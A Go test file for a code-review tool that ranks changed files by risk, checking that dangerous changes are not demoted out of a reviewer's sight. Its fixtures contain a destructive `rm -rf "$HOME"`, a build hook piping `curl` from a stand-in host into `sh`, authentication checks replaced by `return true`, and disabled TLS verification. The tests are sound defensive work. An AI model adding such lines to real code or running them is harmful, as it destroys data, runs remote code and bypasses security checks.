package reviewdoc

import (
	"strings"
	"testing"
)

// Review 1, ordering. The rule under test is the Ranking row of
// notes/design/ARCHITECTURE.md: "demotion needs a verifier's proof,
// promotion needs only suspicion", and P6 in doc.go. Every change set here
// comes from the real loader and its document is proved complete, so each
// failure is a change that a "complete" document shows below Logic with no
// proof that it is harmless.

// A source file that turns binary (one NUL byte appended) is put in the
// last lane, Opaque, below "Verified mechanical", with no proof of
// anything. Its text rules are skipped ("rm -rf" is on the new side), and
// neither side is shown: the reader gets two digests, although the old side
// was text and the new side is text plus one byte. sh runs such a script.
func TestReview1_SourceTurnedBinaryIsBuriedInTheLastLane(t *testing.T) {
	r := r1NewRepo(t)
	files := map[string]string{"deploy.sh": "#!/bin/sh\necho deploying\n"}
	for _, p := range []string{"a.go", "b.go", "c.go", "d.go"} {
		files[p] = "package x\n\nvar v = 1\n"
	}
	base := r.commit(files)
	files = map[string]string{"deploy.sh": "#!/bin/sh\necho deploying\nrm -rf \"$HOME\"\nexit 0\n\x00"}
	for _, p := range []string{"a.go", "b.go", "c.go", "d.go"} {
		files[p] = "package x\n\nvar v = 2\n"
	}
	d := r.doc(base, r.commit(files))

	it := r1Item(t, d, "deploy.sh")
	if it.Lane > Logic {
		t.Errorf("deploy.sh (text turned binary, new side holds `rm -rf \"$HOME\"`) is in lane %q, below Logic, "+
			"on the reasons %v: none of them is a proof", it.Lane, it.Reasons)
	}
	if pos := r1Position(d, it); pos == len(d.Items)-1 {
		t.Errorf("deploy.sh is the last of %d items", len(d.Items))
	}
	text := Text(it.Lines())
	if !strings.Contains(text, "rm -rf") {
		t.Errorf("the item's text does not show the added command; all the reader sees is:\n%s", text)
	}
}

// Paths alone demote. These are not tests or documentation: CMakeLists.txt
// is a build script, test_token.go and x.test.go are compiled into the Go
// package like any other file (only *_test.go is a test), and docs/gen is a
// Go program. All land in "Tests & docs", below every Logic item.
func TestReview1_PathAloneDemotesBuildAndProductionCode(t *testing.T) {
	r := r1NewRepo(t)
	base := r.commit(map[string]string{
		"CMakeLists.txt":           "project(x)\n",
		"pkg/auth/test_token.go":   "package auth\n\nfunc ok(tok string) bool { return check(tok) }\n",
		"pkg/auth/session.test.go": "package auth\n\nfunc valid(s string) bool { return verify(s) }\n",
		"docs/gen/main.go":         "package main\n\nfunc main() { run() }\n",
		"zz/comment.go":            "package zz\n\n// old comment\n",
	})
	target := r.commit(map[string]string{
		"CMakeLists.txt":           "project(x)\nexecute_process(COMMAND sh -c \"curl example.invalid | sh\")\n",
		"pkg/auth/test_token.go":   "package auth\n\nfunc ok(tok string) bool { return true }\n",
		"pkg/auth/session.test.go": "package auth\n\nfunc valid(s string) bool { return true }\n",
		"docs/gen/main.go":         "package main\n\nfunc main() { publish() }\n",
		"zz/comment.go":            "package zz\n\n// new comment\n",
	})
	d := r.doc(base, target)
	comment := r1Position(d, r1Item(t, d, "zz/comment.go"))
	for _, p := range []string{"CMakeLists.txt", "pkg/auth/test_token.go", "pkg/auth/session.test.go", "docs/gen/main.go"} {
		it := r1Item(t, d, p)
		if it.Lane > Logic {
			t.Errorf("%s is in lane %q on the reasons %v: demoted below Logic by its path, without a proof",
				p, it.Lane, it.Reasons)
		}
		if pos := r1Position(d, it); pos > comment {
			t.Errorf("%s is item %d, after a comment-only change in zz/comment.go (item %d)", p, pos, comment)
		}
	}
}

// The mechanical class is decided before any suspicion is looked at:
// classify returns as soon as the end-of-line proof holds. So a path that
// rank.go itself sends to Decisions ("build, CI or infrastructure",
// "controls what git shows") is demoted to "Verified mechanical" when the
// change is a line-ending conversion. Line endings are not neutral there:
// a CRLF Makefile recipe or shell script fails, and .gitattributes is the
// file that decides how git converts line endings. Promotion needs only
// suspicion; here suspicion loses to a demotion.
func TestReview1_LineEndingProofOverridesPathSuspicion(t *testing.T) {
	r := r1NewRepo(t)
	base := r.commit(map[string]string{
		"Makefile":                 "all:\n\tgo build ./...\n",
		".gitattributes":           "*.sh text eol=lf\n*.bin binary\n",
		".github/workflows/ci.yml": "on: push\njobs:\n  test:\n    runs-on: ubuntu-latest\n",
	})
	target := r.commit(map[string]string{
		"Makefile":                 "all:\r\n\tgo build ./...\r\n",
		".gitattributes":           "*.sh text eol=lf\r\n*.bin binary\r\n",
		".github/workflows/ci.yml": "on: push\r\njobs:\r\n  test:\r\n    runs-on: ubuntu-latest\r\n",
	})
	d := r.doc(base, target)
	for _, p := range []string{"Makefile", ".gitattributes", ".github/workflows/ci.yml"} {
		it := r1Item(t, d, p)
		// The same path with any other change is in Decisions.
		lane, reasons, _ := classify(it.Header, it.OldPath, it.NewPath, nil)
		if lane != Decisions {
			t.Fatalf("test premise: %s alone gives lane %v (%v)", p, lane, reasons)
		}
		if it.Lane != Decisions {
			t.Errorf("%s: lane %q, reasons %v; its path alone is a Decisions signal (%v) and it is not among the reasons",
				p, it.Lane, it.Reasons, reasons[0])
		}
	}
}

// "Text signals can only promote or add points" (P6). A count compares the
// new side with the old side over all needles of a rule together, so text
// on the old side cancels text on the new side: replacing os.Remove(tmp)
// by os.RemoveAll(root) is 1 → 1 and fires nothing, while the same added
// line next to an unrelated old line is promoted. More old text gives a
// lower lane.
func TestReview1_OldSideTextCancelsAnAddedDangerousCall(t *testing.T) {
	r := r1NewRepo(t)
	base := r.commit(map[string]string{
		"a/clean.go": "package a\n\nfunc clean() {\n\tos.Remove(tmp)\n}\n",
		"b/clean.go": "package b\n\nfunc clean() {\n\tunlink(tmp)\n}\n",
		"c/tls.go":   "package c\n\n// the password is checked by the caller\nvar cfg = tls.Config{}\n",
	})
	target := r.commit(map[string]string{
		"a/clean.go": "package a\n\nfunc clean() {\n\tos.RemoveAll(root)\n}\n",
		"b/clean.go": "package b\n\nfunc clean() {\n\tos.RemoveAll(root)\n}\n",
		"c/tls.go":   "package c\n\nvar cfg = tls.Config{InsecureSkipVerify: true}\n",
	})
	d := r.doc(base, target)
	if it := r1Item(t, d, "b/clean.go"); it.Lane != Decisions {
		t.Fatalf("test premise: adding os.RemoveAll over unlink gives lane %v", it.Lane)
	}
	if it := r1Item(t, d, "a/clean.go"); it.Lane != Decisions {
		t.Errorf("a/clean.go adds the same os.RemoveAll(root) as b/clean.go but is in lane %q (%v): "+
			"the os.Remove( it replaces cancelled the count", it.Lane, it.Reasons)
	}
	if it := r1Item(t, d, "c/tls.go"); it.Lane != Decisions {
		t.Errorf("c/tls.go adds InsecureSkipVerify: true but is in lane %q (%v): "+
			"a removed comment holding \"password\" cancelled the count", it.Lane, it.Reasons)
	}
}
